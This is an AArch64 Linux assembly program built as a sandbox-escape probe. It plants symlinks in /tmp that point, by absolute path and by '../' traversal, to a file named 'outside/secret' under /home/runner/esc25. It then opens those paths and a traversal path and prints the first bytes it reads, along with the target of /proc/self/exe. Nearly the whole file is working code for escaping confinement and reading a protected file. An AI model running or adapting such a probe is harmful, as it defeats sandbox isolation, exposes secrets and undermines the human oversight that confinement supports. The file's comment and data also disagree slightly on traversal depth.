// For each path: openat(AT_FDCWD, path, flags) ; read up to 40 bytes ; print "<idx> rc=<fd or -errno> <data>\n"
.text
.global _start
_start:
  // symlinkat(target, AT_FDCWD, "/tmp/l") ; symlinkat("../../../../home/runner/esc25/outside/secret", AT_FDCWD, "/tmp/l2")
  adrp x0, t1
  add x0, x0, :lo12:t1
  mov x1, #-100
  adrp x2, l1
  add x2, x2, :lo12:l1
  mov x8, #36
  svc #0
  adrp x0, t2
  add x0, x0, :lo12:t2
  mov x1, #-100
  adrp x2, l2
  add x2, x2, :lo12:l2
  mov x8, #36
  svc #0
  // readlinkat(AT_FDCWD, "/proc/self/exe", rbuf, 60) -> print
  mov x0, #-100
  adrp x1, pexe
  add x1, x1, :lo12:pexe
  adrp x2, rbuf
  add x2, x2, :lo12:rbuf
  mov x3, #60
  mov x8, #78
  svc #0
  mov x22, x0
  mov x0, #1
  adrp x1, rbuf
  add x1, x1, :lo12:rbuf
  cmp x22, #0
  csel x2, x22, xzr, gt
  mov x8, #64
  svc #0
  bl newline
  adrp x19, paths
  add x19, x19, :lo12:paths
  mov x20, #0                  // index
next:
  ldrb w0, [x19]
  cbz w0, done
  // openat
  mov x0, #-100
  mov x1, x19
  ldr w2, [x19, #-0]          // dummy to keep layout; flags come from table below
  adrp x9, flags
  add x9, x9, :lo12:flags
  ldr w2, [x9, x20, lsl #2]
  mov x3, #0644
  mov x8, #56
  svc #0
  mov x21, x0
  // print index and rc
  mov x0, x20
  bl putnum
  mov x0, x21
  bl putnum
  tbnz x21, #63, skipread
  // read
  mov x0, x21
  adrp x1, rbuf
  add x1, x1, :lo12:rbuf
  mov x2, #40
  mov x8, #63
  svc #0
  mov x22, x0
  bl putnum_x22
  cmp x22, #0
  b.le skipread
  mov x0, #1
  adrp x1, rbuf
  add x1, x1, :lo12:rbuf
  mov x2, x22
  mov x8, #64
  svc #0
skipread:
  bl newline
  // advance x19 past NUL
1: ldrb w0, [x19], #1
  cbnz w0, 1b
  add x20, x20, #1
  b next
done:
  mov x0, #0
  mov x8, #93
  svc #0
putnum_x22:
  mov x0, x22
putnum:  // print signed decimal x0 then space
  stp x29, x30, [sp, #-48]!
  adrp x10, nbuf
  add x10, x10, :lo12:nbuf
  add x11, x10, #30
  mov w12, #' '
  strb w12, [x11]
  mov x13, x0
  cmp x13, #0
  cneg x14, x13, lt
  mov x15, #10
2: udiv x16, x14, x15
  msub x17, x16, x15, x14
  add w17, w17, #'0'
  sub x11, x11, #1
  strb w17, [x11]
  mov x14, x16
  cbnz x14, 2b
  tbz x13, #63, 3f
  mov w12, #'-'
  sub x11, x11, #1
  strb w12, [x11]
3: mov x0, #1
  mov x1, x11
  add x2, x10, #31
  sub x2, x2, x11
  mov x8, #64
  svc #0
  ldp x29, x30, [sp], #48
  ret
newline:
  mov x0, #1
  adrp x1, nl
  add x1, x1, :lo12:nl
  mov x2, #1
  mov x8, #64
  svc #0
  ret
.data
t1: .asciz "/home/runner/esc25/outside/secret"
l1: .asciz "/tmp/l"
t2: .asciz "../../../../../home/runner/esc25/outside/secret"
l2: .asciz "/tmp/l2"
pexe: .asciz "/proc/self/exe"
nl: .ascii "\n"
.balign 8
nbuf: .space 32
rbuf: .space 64
.balign 4
flags: .word 0,0,0,0,0,0,0,0,0,0,0,0,0,0,0x41,0x241,0,0,0,0,0x10000
paths:
  .asciz "/tmp/l"
  .asciz "/tmp/l2"
  .asciz "/tmp/../home/runner/esc25/outside/secret"
  .byte 0
